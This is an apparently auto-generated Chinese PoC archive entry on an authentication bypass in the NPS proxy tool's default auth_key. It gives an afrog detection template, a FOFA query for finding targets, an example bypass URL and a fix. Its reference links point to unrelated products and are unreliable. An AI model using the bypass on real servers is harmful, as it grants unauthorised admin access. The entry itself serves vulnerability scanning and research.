---
title: 'nps-default-key: NPS default key'
cve: ''
severity: 高危
type: ''
vendor: ''
product: NPS default key
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nps-default-key.yaml
biupoc_url: https://poc.biu.life/ti/obwy-W_9tK577tqmTRnGKxpHG4m6aHi8C5S5wjteaRsNNp4_aCNko5FuXq7qiN7Ywg
references:
- https://learn.microsoft.com/en-us/windows-server/networking/technologies/nps/nps-plan-server
- https://www.nps.gov/subjects/developer/guides.htm
- https://docs.microfocus.com/NNMi/10.30/Content/Administer/Hardening/confCC2b_pwd.htm
- https://thalesdocs.com/sta/agents/nps/nps_settings/index.html
- https://www.a6n.co.uk/2023/11/remediate-nps-8021x-lockouts.html
- https://learn.microsoft.com/en-us/windows-server/networking/technologies/nps/nps-manage-register
- https://learn.microsoft.com/en-us/windows-server/networking/technologies/nps/nps-top
- https://www.nps.gov/subjects/developer/get-started.htm
- https://learn.microsoft.com/en-us/entra/identity/authentication/howto-mfa-nps-extension-advanced
---

# nps-default-key: NPS default key

> 数据来源：[BiuPoC](https://poc.biu.life/ti/obwy-W_9tK577tqmTRnGKxpHG4m6aHi8C5S5wjteaRsNNp4_aCNko5FuXq7qiN7Ywg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：NPS default key
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

nps在默认情况下，允许使用auth_key和timestamp两个参数即可绕过身份验证进入后台(密钥是基于当前时间的时间戳进行哈希计算生成的，只有20s的操作时间，到期之后可尝试生成新的auth_key和timestamp进行后续利用)，修复方式：将nps.conf中#auth_key=test注释去掉；重新编译，不要下载GitHub现成版本fofa: body="NPS" || product="nps"；只有使用了默认key才可以尝试利用，利用示例：url后边直接访问Index/Index?auth_key=8796e03429632be8992af4e12c2ff69b&timestamp=1685545695

## PoC

```yaml
id: nps-default-key

info:
  name: NPS default key
  author: li1u
  severity: critical
  verified: true
  description: |-
    nps在默认情况下，允许使用auth_key和timestamp两个参数即可绕过身份验证进入后台(密钥是基于当前时间的时间戳进行哈希计算生成的，只有20s的操作时间，到期之后可尝试生成新的auth_key和timestamp进行后续利用)，修复方式：将nps.conf中#auth_key=test注释去掉；重新编译，不要下载GitHub现成版本
    fofa: body="NPS" || product="nps"；只有使用了默认key才可以尝试利用，利用示例：url后边直接访问Index/Index?auth_key=8796e03429632be8992af4e12c2ff69b&timestamp=1685545695
  created: 2023/06/01
  tags: nps,defaultkey,fileread

rules:
  r1:
    request:
      method: GET
      path: /auth/getauthkey
    expression: response.status == 200 && response.body.bcontains(b'"5acabcf051cd55abca03d18294422e01"')
expression: r1()
```

独立文件：[`pocs/2025/2025_nps-default-key-nps-default-key.yaml`](../../pocs/2025/2025_nps-default-key-nps-default-key.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/nps-default-key.yaml
- https://learn.microsoft.com/en-us/windows-server/networking/technologies/nps/nps-plan-server
- https://www.nps.gov/subjects/developer/guides.htm
- https://docs.microfocus.com/NNMi/10.30/Content/Administer/Hardening/confCC2b_pwd.htm
- https://thalesdocs.com/sta/agents/nps/nps_settings/index.html
- https://www.a6n.co.uk/2023/11/remediate-nps-8021x-lockouts.html
- https://learn.microsoft.com/en-us/windows-server/networking/technologies/nps/nps-manage-register
- https://learn.microsoft.com/en-us/windows-server/networking/technologies/nps/nps-top
- https://www.nps.gov/subjects/developer/get-started.htm
- https://learn.microsoft.com/en-us/entra/identity/authentication/howto-mfa-nps-extension-advanced
